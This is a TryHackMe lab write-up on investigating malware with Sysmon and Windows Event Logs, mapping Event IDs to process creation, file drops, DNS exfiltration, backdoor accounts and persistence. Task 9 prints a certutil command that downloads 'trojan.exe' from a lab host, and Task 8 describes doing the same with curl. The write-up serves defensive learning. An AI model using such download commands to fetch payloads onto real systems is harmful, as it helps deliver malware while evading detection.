Sysmon & Windows Event Log Analysis

Malware investigation lab using Sysmon and Windows Event Logs on TryHackMe. The core skill here is knowing which Event ID to look for depending on what kind of activity you're tracking - process creation, file drops, network connections, new accounts and so on.

**Tools used:** Sysmon, Windows Event Viewer  
**Platform:** TryHackMe

---

## Overview

Sysmon (System Monitor) is a Windows tool that logs detailed system activity to the Event Log. Each type of activity has its own Event ID - once you know which ID maps to what, you can trace exactly what malware did on a system step by step.

| Event ID | What it tracks |
|----------|---------------|
| 1  | Process creation |
| 11 | File created |
| 15 | File stream created (downloads) |
| 22 | DNS query |
| 4625 | Failed login attempt |
| 4697 | Service installed |
| 4698 | Scheduled task created |
| 4720 | New user account created |

---

## Task 1 - Process Creation
Which USB file was launched by the user?

**Event ID used: 1 (Process Create)**

Process creation events show you exactly what ran on the system — the process name, who launched it, and from where. Filtering by Event ID 1 was the starting point for understanding what was executing on the machine.

![Task 1](task1.png)

---

## Task 2 - Where the Malware Dropped
Which suspicious file did the malware drop the disk?

**Event ID used: 11 (File Create)**

File creation events tell you where files landed on the system. Switching to Event ID 11 showed where the malware was dropped - the exact path on disk.

![Task 2](task2.png)

---

## Task 3 - USB Drive Activity
To which other USB did the malware propagate?

**Event ID used: 11 (File Create)**

Still on Event ID 11, I continued tracking malware activity and identified another USB drive connected to the machine. File creation events tied to removable drives show up here, which is useful for spotting lateral movement via physical media.

![Task 3](task3.png)

---

## Task 4 - Suspicious Directory in Command Line
Looking at Sysmon logs, what directory does the stealer create?

**Event ID used: 1 (Process Create)**

Back to Event ID 1, but this time I focused on the command line field rather than just the process name. Malware often runs from unusual directories - temp folders, AppData, random paths, so I looked through command line entries for anything that didn't belong. Found a suspicious directory.

![Task 4](task4.png)

---

## Task 5 - xcopy Command
Which three file extensions does the malware search for?

**Event ID used: 1 (Process Create)**

Still in Event ID 1, I filtered command line entries for xcopy - a Windows command used to copy files. Attackers use it to move or replicate files across the system. Found the relevant command from there.

![Task 5](task5.png)

---

## Task 6 - Clipboard Activity
Which PowerShell cmdlet does the malware use to get clipboard content?

**Event ID used: 1 (Process Create)**

Filtered command line entries for clipboard-related commands. Clipboard monitoring or manipulation is sometimes used by malware to capture sensitive data like passwords or crypto wallet addresses.

![Task 6](task6.png)

---

## Task 7 - DNS Query
Which domain does the malware exfiltrate the data to?

**Event ID used: 22 (DNS Query)**

Event ID 22 logs every DNS lookup made by the system. Filtering here and looking at the Query Name field showed what domains the malware was trying to reach a key indicator of command and control communication.

![Task 7](task7.png)

---

## Task 8 - Downloading a File with curl
Open the Chrome browser on the VM and navigate to the URL. What is the flag in the response?

Used curl.exe to download a file from a suspicious domain (appsforfree.thm/trojan.exe) and save it as a .txt file to be able to read its contents. Then used dir to confirm it was created and opened it. This task showed how attackers use built-in Windows tools like curl to pull payloads from the internet without raising immediate suspicion.

![Task 8](task8.png)

---

## Task 9 - certutil Abuse
Continue with the same CMD and URL, but now using certutil.exe. What is the flag?

Following on from Task 8, this time I used certutil.exe instead of curl to download the same file from the same URL. The command was:

```
certutil.exe -urlcache -f http://appsforfree.thm/trojan.exe notrojan.txt
```

Then type notrojan.txt to read the contents. The point of this task is understanding why certutil is dangerous - it's a legitimate built-in Windows tool for handling certificates, but attackers abuse it to download payloads because it's already on every Windows machine and doesn't look suspicious at first glance.

![Task 9](task9.png)

---

## Task 10 - Suspicious Download
Which suspicious archive did the user download?

**Event ID used: 15 (File Stream Created)**

Event ID 15 captures files downloaded from the internet - they get a special marker called a Zone Identifier. At first glance several .exe files looked suspicious, but filtering specifically by Event ID 15 narrowed it down to the confirmed malicious download.

![Task 10](task10.png)

---

## Task 11 - Failed Login Attempts
How many times did the threat actor fail to log in to the Administrator?

**Event ID used: 4625**

Windows logs every failed login with Event ID 4625. Filtering by this showed the failed authentication attempts on the system - useful for detecting brute force or unauthorized access attempts.

![Task 11](task11.png)

---

## Task 12 - New Account Created
After the succesful login, which backdoor user did the attacker create?

**Event ID used: 4720**

Event ID 4720 fires whenever a new user account is created. Attackers create backdoor accounts to maintain persistent access even if their malware is removed. Filtered here and found the new account name.

![Task 12](task12.png)

---

## Task 13 - Malware Service Installed
Which Windows service was created to persist the Nessie malware?

**Event ID used: 4697**

Services that start automatically on boot are a classic persistence technique. Event ID 4697 logs new service installations. Searched for the nessie malware and found the service name it registered under.

![Task 13](task13.png)

---

## Task 14 - Scheduled Task with Troy Malware
Which scheduled task was created to persist the Troy malware?

**Event ID used: 4698**

Event ID 4698 logs scheduled task creation - another common persistence method. Filtered here and searched command line entries for Troy malware activity. Found the task name it was hiding under.

![Task 14 - search](task14.1.png)

![Task 14 - task name](task14.2.png)

---

## What I learned

The biggest takeaway from this lab is that malware rarely does just one thing - it creates processes, drops files, makes DNS requests, installs services and creates accounts. Knowing which Event ID maps to which behaviour means you can follow that trail step by step rather than searching through thousands of random events.

---

**Platform:** TryHackMe | **Tools:** Sysmon, Windows Event Viewer
